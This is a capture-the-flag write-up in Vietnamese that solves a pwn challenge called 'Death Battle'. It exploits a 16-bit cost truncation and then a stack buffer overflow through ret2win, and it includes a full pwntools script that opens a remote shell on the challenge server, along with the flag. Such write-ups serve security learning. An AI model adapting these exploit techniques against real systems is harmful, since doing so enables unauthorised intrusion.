# Death Battle

**Category:** Pwn  
**Binary:** arena  

## 1. Checksec và phân tích ban đầu

Dùng checksec để kiểm tra các cơ chế bảo vệ của binary.

```bash
checksec --file=./arena
```

![image](https://hackmd.io/_uploads/Bk5xAmTeXe.png)

Binary không bật Canary và PIE. Khi kiểm tra các hàm bằng Ghidra, thấy hàm `win()` có gọi `system("/bin/sh")` nhưng không được sử dụng trong luồng thực thi thông thường.

Vì vậy, tôi nghĩ đến hướng khai thác ret2win để ghi đè địa chỉ trả về để chuyển chương trình đến hàm `win()`.

![image](https://hackmd.io/_uploads/BJwwgEpeXl.png)

## 2. Phân tích luồng chương trình

Bắt đầu đọc hàm `main()` và thấy bốn hàm:

- `choose_hero()`
- `tournament()`
- `seal_shop()`
- `archive()`

Tiếp tục phân tích các hàm này để tìm cách tiếp cận hàm `win()`.

![image](https://hackmd.io/_uploads/HyaakB6g7e.png)

Đến `seal_shop()`, nhận thấy phần tính toán giá và thanh toán hơi phức tạp nên quyết định kiểm tra kỹ hơn.

## 3. Khai thác lỗi trong seal_shop()

Thấy hàm `market_rate()`:

```c
return (uint)*(ushort *)(param_1 + 6) * 900 + 0x4b0;
```

Hàm này tính giá mỗi seal dựa trên số trận thắng. Sau khi thắng hai trận, giá mỗi seal là:

```text
2 * 900 + 1200 = 3000
```

Nhìn tiếp `record_order()`, thấy tổng chi phí được lưu vào một trường 16-bit:

```c
param_1[2] = sVar1 * param_3;
```

Trong khi đó, `settle_order()` đọc giá trị này dưới dạng `unsigned short`.

Điều này có thể gây ra integer truncation khi tổng chi phí vượt quá giới hạn của kiểu dữ liệu 16-bit (65535).

Sau khi hoàn thành tournament, người chơi có 5000 gold. Vì vậy, mua 22 seals chỉ bị tính 464 gold, đủ để vượt qua điều kiện thanh toán =)))) (lưu ý là nếu chọn 1 số quá lớn thì nó sẽ overflow 1 số cũng quá lớn và không được).

Chọn 22 seals là pass.

![image](https://hackmd.io/_uploads/SJsfAXTxmg.png)
![image](https://hackmd.io/_uploads/B1n7CXagmx.png)

![image](https://hackmd.io/_uploads/B1gH07aemx.png)

## 4. Phân tích archive()

Sau khi mua đủ seals, chương trình chuyển sang hàm `archive()`.

Trong hàm này, thấy đoạn code:

```c
undefined1 local_58[76];

fread(local_58, 1, 0x68, stdin);
```

Buffer chỉ có kích thước 76 bytes, nhưng `fread()` có thể đọc tối đa 104 bytes.

Do đó, dữ liệu đầu vào có thể vượt quá kích thước buffer và ghi đè các dữ liệu khác trên stack, dẫn đến **stack buffer overflow.**

**Đây chính là vị trí có thể khai thác để thực hiện ret2win.**

![image](https://hackmd.io/_uploads/HJs0J4Te7l.png)

## 5. Xây dựng payload

Sau khi xác định được offset cần thiết để ghi đè địa chỉ trả về là **88 bytes.**

Địa chỉ hàm `win()`:

```text
0x4011b6
```

Địa chỉ gadget `ret`:

```text
0x401016
```

Ban đầu, tôi thử chuyển thẳng đến `win()` nhưng gặp vấn đề về stack alignment. Nên là thêm một gadget `ret` trước địa chỉ hàm `win()`.

Payload:

```python
payload = b'A' * 88
payload += p64(0x401016)
payload += p64(0x4011b6)
```

![image](https://hackmd.io/_uploads/rJ90QrTgXe.png)

## 6. Exploit

Sau khi hoàn thành payload, dùng pwntools để tự động hóa quá trình:

```python
from pwn import *

HOST = "45.122.249.68"
PORT = 10381

WIN_ADDR = 0x4011b6
RET_ADDR = 0x401016
OFFSET = 88

context.arch = 'amd64'

p = remote(HOST, PORT)

payload = b'A' * OFFSET
payload += p64(RET_ADDR)
payload += p64(WIN_ADDR)

# Choose hero
p.sendlineafter(b'> ', b'1')

# First battle
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'1')

# Second battle
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'1')

# Buy 22 seals
p.sendlineafter(b'> ', b'22')

# Trigger buffer overflow
p.recvuntil(b"Write your champion's inscription:\n")
p.send(payload)

p.interactive()
```

Sau khi chạy exploit, chương trình gọi được hàm `win()` và mở shell thành công.

![image](https://hackmd.io/_uploads/BJZcJV6g7e.png)

## 7. Lấy flag

Sau khi có shell, chỉ cần kiểm tra thư mục gốc là thấy file `flag.txt`.

```bash
cd /
cat flag.txt
```

Flag:

```text
W1{th3_l4st_ch4mp10n_st4nds}
```

![image](https://hackmd.io/_uploads/B1IwkNpgQg.png)
